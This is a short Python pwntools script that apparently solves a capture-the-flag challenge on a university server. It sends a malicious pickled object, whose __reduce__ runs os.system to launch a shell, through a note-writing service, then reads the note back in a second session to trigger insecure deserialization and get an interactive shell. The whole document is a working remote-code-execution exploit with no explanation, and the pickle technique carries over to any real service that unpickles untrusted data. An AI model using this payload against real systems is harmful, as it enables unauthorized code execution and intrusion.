from pwn import remote
import os, time, pickle

class RCE:
    def __reduce__(self):
        return os.system, ('./bin/bash',)


SERVER = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 25653

def create_session():
    return remote(SERVER, PORT, timeout=9999)

def send_username(s):
    s.recvuntil(b'Username:')
    s.sendline(b'kuuki')

def choose_classy_read(s):
    s.recvuntil(b'>>> ')
    s.sendline(b'0')

def choose_free_write(s):
    s.recvuntil(b'>>> ')
    s.sendline(b'1')
    s.recvuntil(b'>>> ')
    s.sendline(b'1')

def write_note(s, content):
    s.recvuntil(b'note_name:')
    s.sendline(b'note')
    s.recvuntil(b'note_content:')
    s.sendline(content)
    s.sendline()

def read_note(s):
    s.recvuntil(b'>>> ')
    s.sendline(b'0')
    s.recvuntil(b'note_name:')
    s.sendline(b'note')
    s.interactive()


read_s = create_session()
write_s = create_session()

send_username(read_s)
choose_classy_read(read_s)

send_username(write_s)
choose_free_write(write_s)

write_note(write_s, pickle.dumps(RCE()))
time.sleep(0.5)
read_note(read_s)
